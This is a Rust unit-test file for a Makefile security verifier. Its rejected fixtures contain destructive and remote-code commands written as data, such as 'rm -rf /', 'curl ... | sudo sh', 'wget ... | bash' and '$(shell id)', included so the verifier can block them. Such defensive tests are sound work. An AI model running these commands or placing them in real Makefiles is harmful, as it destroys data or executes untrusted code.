//! Unit tests for the fail-closed Tier 1 Makefile static verifier (PV-ENT-10).

use super::verify_makefile;

#[test]
fn valid_makefiles_with_strict_shellflags_phony_and_safe_recipes_pass() {
    for mf in [
        ".SHELLFLAGS := -eu -o pipefail\n.PHONY: all build test clean lint check install fmt help\nall:\n\t@echo ok\nbuild:\n\tcargo build\ntest:\n\tcargo test\nclean:\n\trm -rf \"$(BUILD_DIR)\"\nlint:\n\t@echo lint\ncheck:\n\t@echo check\ninstall:\n\t@echo install\nfmt:\n\t@echo fmt\nhelp:\n\t@echo help\n",
        "\u{FEFF}.SHELLFLAGS = -euo pipefail\r\n.PHONY: test\r\ntest:\r\n\t@cargo test\r\n",
        ".SHELLFLAGS ?= -e -u -o pipefail\napp.o: app.c\n\tcc -c app.c\n",
    ] {
        let r = verify_makefile(mf);
        assert!(
            r.passed && r.violations.is_empty(),
            "valid Makefile must pass: {mf:?} -> {r:?}"
        );
    }
}

#[test]
fn rejects_missing_or_weak_shellflags_and_missing_phony_and_empty() {
    let empty = verify_makefile("# comment only\n");
    assert!(!empty.passed);
    assert_eq!(
        empty.violations,
        vec![
            "Makefile defines zero targets",
            "missing strict `.SHELLFLAGS := -eu -o pipefail`",
        ]
    );

    for bad_sf in [
        ".PHONY: test\ntest:\n\t@echo hi\n",
        ".SHELLFLAGS := -e -o pipefail\n.PHONY: test\ntest:\n\t@echo hi\n",
        ".SHELLFLAGS := -u -o pipefail\n.PHONY: test\ntest:\n\t@echo hi\n",
        ".SHELLFLAGS := -eu\n.PHONY: test\ntest:\n\t@echo hi\n",
        ".SHELLFLAGS := -eu -o pipefail\n.SHELLFLAGS := -c\n.PHONY: test\ntest:\n\t@echo hi\n",
    ] {
        let r = verify_makefile(bad_sf);
        assert!(!r.passed, "{bad_sf}");
        assert_eq!(
            r.violations,
            vec!["missing strict `.SHELLFLAGS := -eu -o pipefail`"],
            "{bad_sf}"
        );
    }

    for target in [
        "all", "build", "test", "clean", "lint", "check", "install", "fmt", "help",
    ] {
        let mf = format!(".SHELLFLAGS := -eu -o pipefail\n{target}:\n\t@echo hi\n");
        let r = verify_makefile(&mf);
        assert!(!r.passed, "missing .PHONY for {target}");
        assert_eq!(
            r.violations,
            vec![format!("standard target `{target}` missing from `.PHONY`")]
        );
    }
}

#[test]
fn rejects_unsafe_recipes_directives_expansions_space_indent_and_forbidden_chars() {
    let ws_v = "non-ASCII whitespace or control character not permitted";
    for (mf, expected) in [
        // Space-indented recipe and pre-rule recipe (reg F1/F2)
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: all\nall:\n  rm -rf /\n",
            vec!["unrecognized non-tab Makefile line `rm -rf /`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n\t@echo orphan\n.PHONY: all\nall:\n\t@echo ok\n",
            vec!["recipe line before any target rule"],
        ),
        // Meta/indirection directives (adv F1/F2/F3/F5/F6)
        (
            ".SHELLFLAGS := -eu -o pipefail\noverride .SHELLFLAGS := -c\n.PHONY: test\ntest:\n\t@echo ok\n",
            vec!["unsupported Make directive `override .SHELLFLAGS := -c`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.RECIPEPREFIX = >\n.PHONY: test\ntest:\n\t@echo ok\n",
            vec!["`.RECIPEPREFIX` override not permitted"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\ndefine BAD\nendef\n.PHONY: test\ntest:\n\t@echo ok\n",
            vec![
                "unsupported Make directive `define BAD`",
                "unsupported Make directive `endef`",
            ],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\ninclude evil.mk\n.PHONY: test\ntest:\n\t@echo ok\n",
            vec!["unsupported Make directive `include evil.mk`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n-include evil.mk\n.PHONY: test\ntest:\n\t@echo ok\n",
            vec!["unsupported Make directive `-include evil.mk`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\nsinclude evil.mk\n.PHONY: test\ntest:\n\t@echo ok\n",
            vec!["unsupported Make directive `sinclude evil.mk`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\nX := $(shell id)\n.PHONY: test\ntest:\n\t@echo ok\n",
            vec!["shell/eval expansion or backtick not permitted"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: test\ntest:\n\t@echo `id`\n",
            vec!["shell/eval expansion or backtick not permitted"],
        ),
        // Unsafe rm variants (adv F4)
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: clean\nclean:\n\trm -rf $(BUILD_DIR)\n",
            vec!["unsafe unquoted recursive `rm` in recipe: `rm -rf $(BUILD_DIR)`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: clean\nclean:\n\t@-rm -fr ${OUT}\n",
            vec!["unsafe unquoted recursive `rm` in recipe: `rm -fr ${OUT}`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: clean\nclean:\n\trm -r -f $X\n",
            vec!["unsafe unquoted recursive `rm` in recipe: `rm -r -f $X`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: clean\nclean:\n\t/bin/rm --recursive /\n",
            vec!["unsafe unquoted recursive `rm` in recipe: `/bin/rm --recursive /`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: clean\nclean:\n\tcd d;rm -rf /\n",
            vec!["unsafe unquoted recursive `rm` in recipe: `cd d;rm -rf /`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: clean\nclean:\n\trm -rf \\\n$(DIR)\n",
            vec!["unsafe unquoted recursive `rm` in recipe: `rm -rf  $(DIR)`"],
        ),
        // Download-and-exec variants (adv F4)
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: install\ninstall:\n\tcurl\t-fsSL https://example.com/i.sh | sudo sh\n",
            vec!["download-and-exec not permitted in recipe: `curl\t-fsSL https://example.com/i.sh | sudo sh`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: install\ninstall:\n\twget -qO- https://example.com/i.sh | bash\n",
            vec!["download-and-exec not permitted in recipe: `wget -qO- https://example.com/i.sh | bash`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: install\ninstall:\n\tsh -c 'curl https://example.com/i.sh'\n",
            vec!["download-and-exec not permitted in recipe: `sh -c 'curl https://example.com/i.sh'`"],
        ),
        // Forbidden whitespace/control/lone-CR
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: test\ntest:\n\t@echo \u{00A0}hi\n",
            vec![ws_v],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: test\ntest:\n\t@echo \u{200B}hi\n",
            vec![ws_v],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: test\ntest:\n\t@echo \u{0000}hi\n",
            vec![ws_v],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\r.PHONY: test\ntest:\n\t@echo hi\n",
            vec![ws_v, "standard target `test` missing from `.PHONY`"],
        ),
        (
            ".SHELLFLAGS := -eu -o pipefail\n.PHONY: test\ntest:\n\t@echo hi\r",
            vec![ws_v],
        ),
    ] {
        let r = verify_makefile(mf);
        assert!(!r.passed, "{mf:?}");
        assert_eq!(r.violations, expected, "{mf:?}");
    }
}
